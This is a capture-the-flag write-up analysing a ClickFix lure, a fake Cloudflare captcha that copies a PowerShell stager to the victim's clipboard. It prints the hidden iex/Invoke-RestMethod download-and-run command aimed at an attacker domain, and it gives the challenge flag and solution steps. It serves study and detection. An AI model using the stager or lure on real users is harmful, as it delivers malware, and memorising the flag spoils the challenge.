# Click Bait — TCS HackQuest (100 pts)

> She thought she was completing a routine browser check. Three keystrokes later, everything appeared normal, but hours later, her account was acting without her knowledge.
>
> The site is gone, but a copy remains. Trace her actions, uncover what the fake verification really did, and recover what the attacker left behind.

**Flag:** `HQ11{cf6429be1bc8044e9f1e70a65c821456}`

---

## What's in the archive

Two zip layers again, then four files that tell a small story on their own: a fake Cloudflare page (`index.html`), its stylesheet (`style.css`), the payload (`Verification_Tool.ps1`), and an incident responder's note.

![Unpacking and reading the analyst note](screenshots/01-unpacking.png)

The note is worth reading twice. It describes a ClickFix lure: the fake "Verify you are human" box tells the victim to press Win+R, paste, and hit Enter. That gets around every email and browser control at once because the person runs the command themselves. It also warns that the C2 is dead, so the payload can't fetch anything anymore, and that everything needed is already in the archive.

That last part is the actual puzzle. The malware is broken in isolation, and we have to reconstruct what it would have done.

## The fake captcha

The page pretends to check a box, but there's no verification behind it. Clicking the captcha writes a command straight to the clipboard and then reveals the Win+R instructions. The command is a one-liner stager:

![Stager written to the clipboard](screenshots/02-stager.png)

```
powershell -w hidden -Command "iex (Invoke-RestMethod -Uri 'http://update-browser-cdn.xyz/Verification_Tool.ps1')"
```

`-w hidden` keeps the window invisible, and `iex` runs whatever comes back. The victim sees a spinner and a checked box. In reality they just executed a remote script.

## Inside the payload

The PowerShell file starts with a fake progress bar ("Installing Root Certificates..."), which is there purely to keep the victim calm, then defines a tiny function named `b7_x`. Reading the loop, it's a repeating-key XOR: base64-decode the ciphertext, take an ASCII key, XOR each byte with `key[j % len(key)]`.

The interesting part is how the key is built. Two fragments:

- `$s6f = "ODM0Zg=="` is hardcoded in the script. Base64-decodes to `834f`.
- `$p8` comes from a regex match on the response body of `http://update-browser-cdn.xyz/style.css`, looking for `x-content-hash:`. In the mirrored copy that value is sitting in the first line of the local stylesheet, disguised as a CSS comment: `/* x-content-hash: ZTJhZg== */`, which decodes to `e2af`.

![Recovering both key fragments](screenshots/03-key-material.png)

So the key is `834f` + `e2af` = `834fe2af`. Splitting it across the script and a file the page already loads is a simple trick, but it means you can't decrypt anything from the script alone. This is also what the note meant about reading it with your own eyes: a scraper that only pulls visible page text never looks at CSS comments, and the payload never appears in plain form anywhere.

![The XOR routine and key assembly](screenshots/04-decryptor-logic.png)

## Decrypting

I wrote a small script (`decrypt.py`, included in this folder) that pulls the ciphertext and both fragments out of the mirrored files and XORs them with the assembled key. No guessing, no brute force:

```bash
python3 decrypt.py
```

Output:

```
Write-Progress -Activity "System Verification" -Status "100% Complete" -PercentComplete 100
Start-Sleep -Seconds 2

# Verification complete. Your flag:

HQ11{cf6429be1bc8044e9f1e70a65c821456}
```

![Decrypted payload and flag](screenshots/05-decrypted-payload.png)

## Takeaway

The malware itself is unremarkable. What makes it work is the delivery: a convincing page, a clipboard write, and an instruction the victim follows by hand. The encryption is repeating-key XOR with an 8-character key split across two files, which is obfuscation, not cryptography. If the C2 were still alive, the same eight bytes would decrypt it in seconds.

From a hunting perspective, two things are worth remembering. First, clipboard-write behavior on a page is a strong ClickFix indicator; no legitimate captcha needs you to run anything. Second, payloads often ship their own key material with them, so a dead C2 doesn't mean a dead sample. Read the whole file, comments included.

## Quick reference

```bash
unzip CT20265010162_Click_Bait-4be373D5Bd.zip
unzip click_bait_4be373D5Bd.zip

# key = base64("ODM0Zg==") + base64(hash in style.css) = 834fe2af
python3 decrypt.py
```

Flag: `HQ11{cf6429be1bc8044e9f1e70a65c821456}`
